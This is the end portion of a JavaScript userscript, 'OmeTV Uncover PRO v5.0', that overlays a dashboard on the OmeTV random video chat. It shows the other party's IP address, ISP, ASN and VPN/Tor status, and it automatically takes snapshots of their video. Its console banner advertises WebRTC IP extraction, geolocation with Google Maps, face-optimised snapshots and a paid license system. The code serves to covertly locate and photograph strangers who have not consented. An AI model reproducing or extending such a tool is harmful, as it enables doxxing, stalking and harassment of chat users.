                            <span class="data-value ${data.security?.is_geolocation_accurate ? 'green' : 'gold'}">${data.security?.is_geolocation_accurate ? '✅ Accurate' : '⚠️ Uncertain'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">📡 ASN</span>
                            <span class="data-value">${data.asn?.asn || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🏢 ASN Name</span>
                            <span class="data-value" style="font-size: 12px;">${data.asn?.name || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🔗 ASN Route</span>
                            <span class="data-value" style="font-size: 11px; color: #777;">${data.asn?.route || 'N/A'}</span>
                        </div>
                    </div>
                </div>
                <div style="margin-top: 14px; padding: 12px; background: rgba(0,0,0,0.2); border-radius: 10px; border: 1px solid rgba(255,255,255,0.03);">
                    <div style="font-size: 10px; color: #444; text-transform: uppercase; letter-spacing: 0.5px; margin-bottom: 4px;">🛡️ Security Summary</div>
                    <div style="font-size: 12px; color: ${data.security?.is_proxy || data.security?.is_vpn || data.security?.is_tor ? '#ff4444' : '#00ff88'};">
                        ${data.security?.is_proxy || data.security?.is_vpn || data.security?.is_tor ? '⚠️ Security risks detected' : '✅ Clean connection'}
                    </div>
                </div>
            </div>
        `;
        securityDiv.innerHTML = securityHtml;

        // ====== TAB: NETWORK ======
        const networkHtml = `
            <div style="animation: slideIn 0.3s ease-out;">
                <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 6px 16px;">
                    <div>
                        <div class="data-row">
                            <span class="data-label">📡 Network Type</span>
                            <span class="data-value">${data.asn?.type || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🌐 ASN</span>
                            <span class="data-value purple">${data.asn?.asn || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🏢 ISP</span>
                            <span class="data-value">${data.isp || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🏛️ Organization</span>
                            <span class="data-value" style="font-size: 12px;">${data.organization || 'N/A'}</span>
                        </div>
                    </div>
                    <div>
                        <div class="data-row">
                            <span class="data-label">🔗 Connection</span>
                            <span class="data-value green">${data.security?.is_proxy ? '⚠️ Proxy' : '✅ Direct'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">📡 ASN Route</span>
                            <span class="data-value" style="font-size: 11px; color: #777;">${data.asn?.route || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">📶 Network Type</span>
                            <span class="data-value">${data.asn?.type || 'N/A'}</span>
                        </div>
                        <div class="data-row">
                            <span class="data-label">🔐 Encryption</span>
                            <span class="data-value green">✅ Active</span>
                        </div>
                    </div>
                </div>
                <div style="margin-top: 14px; padding: 12px; background: rgba(0,0,0,0.2); border-radius: 10px; border: 1px solid rgba(255,255,255,0.03);">
                    <div style="font-size: 10px; color: #444; text-transform: uppercase; letter-spacing: 0.5px; margin-bottom: 4px;">📊 Network Summary</div>
                    <div style="font-size: 11px; color: #555; display: flex; justify-content: space-between;">
                        <span>IP: ${ip}</span>
                        <span>ISP: ${data.isp || 'N/A'}</span>
                        <span>ASN: ${data.asn?.asn || 'N/A'}</span>
                    </div>
                </div>
            </div>
        `;
        networkDiv.innerHTML = networkHtml;

        // ====== AUTO SNAPSHOT ======
        let attempts = 0;
        const wait = setInterval(() => {
            attempts++;
            const video = getRemoteVideo();
            if (video && video.readyState >= 2) {
                clearInterval(wait);
                takeSnapshot();
            } else if (attempts > 30) {
                clearInterval(wait);
                console.log("Snapshot timeout");
            }
        }, 200);

    } catch (e) {
        const errorHtml = `
            <div style="text-align: center; color: #ff4444; padding: 40px 0;">
                <span style="font-size: 44px; display: block; margin-bottom: 12px;">⚠️</span>
                <div style="font-weight: 500; font-size: 15px;">Failed to fetch data</div>
                <div style="font-size: 12px; color: #444; margin-top: 4px;">Check API key or network</div>
                <div style="font-size: 11px; color: #333; margin-top: 8px;">${e.message || ''}</div>
            </div>
        `;
        infoDiv.innerHTML = errorHtml;
        geoDiv.innerHTML = errorHtml;
        securityDiv.innerHTML = errorHtml;
        networkDiv.innerHTML = errorHtml;
        console.error("Geo fetch error:", e);
    }
}



setInterval(() => {
    const ts = document.getElementById('timestamp');
    if (ts) ts.textContent = new Date().toLocaleTimeString();
}, 1000);



console.log('%c╔═══════════════════════════════════════════════╗', 'color: #00d2ff;');
console.log('%c║  🔥 OmeTV Uncover PRO v5.0 - ULTIMATE EDITION  ║', 'color: #00d2ff; font-size: 16px; font-weight: 800;');
console.log('%c╚═══════════════════════════════════════════════╝', 'color: #00d2ff;');
console.log('');
console.log('%c👑 Developer: @redXunits', 'color: #888; font-size: 13px;');
console.log('%c⚡ Enhanced by @@Anonyme0001s_bot', 'color: #a855f7; font-size: 13px; font-weight: 600;');
console.log('%c📅 2024 • All rights reserved', 'color: #444; font-size: 11px;');
console.log('');
console.log('%c📌 FEATURES:', 'color: #00ff88; font-size: 14px; font-weight: 700;');
console.log('  • 🔐 Advanced License System');
console.log('  • 🌐 Real-time IP extraction via WebRTC');
console.log('  • 🗺️ Premium geo-location with 20+ data points');
console.log('  • 📸 Auto-snapshot with face detection optimization');
console.log('  • 🎨 Premium dark UI with glassmorphism');
console.log('  • 🖱️ Drag & drop with smooth animations');
console.log('  • 🔒 Proxy/VPN/Tor detection');
console.log('  • 🗣️ Multi-language support display');
console.log('  • 📍 Google Maps integration');
console.log('  • 📊 4-tab comprehensive dashboard');
console.log('  • 🛡️ Real-time security analysis');
console.log('  • 🌐 Network diagnostics');
console.log('  • 🎯 Risk score calculation');
console.log('');
console.log('%c✅ OmeTV Uncover PRO loaded successfully', 'color: #00ff88; font-size: 13px; font-weight: 700;');
console.log('%c🔓 Enter your license key to unlock all features', 'color: #ffc800; font-size: 12px;');

// ============================================================
// 🔓 EXPOSE FUNCTIONS
// ============================================================

window.__omeTV = {
    panel: document.getElementById('omePanel'),
    getLocation,
    takeSnapshot,
    getRemoteVideo,
    data: () => collectedData,
    geoData: () => geoData,
    ip: () => currentIp,
    license: { 
        activate: activateBtn.click, 
        status: () => license.getStatus(),
        isValid: () => isLicensed
    },
    tabs: {
        switch: (tab) => {
            tabBtns.forEach(b => b.classList.remove('active'));
            document.querySelector(`.tabBtn[data-tab="${tab}"]`)?.classList.add('active');
            Object.keys(tabContents).forEach(key => {
                tabContents[key].style.display = key === tab ? 'block' : 'none';
            });
        }
    }
};

console.log('%c💡 Type __omeTV to access controls', 'color: #555; font-size: 11px;');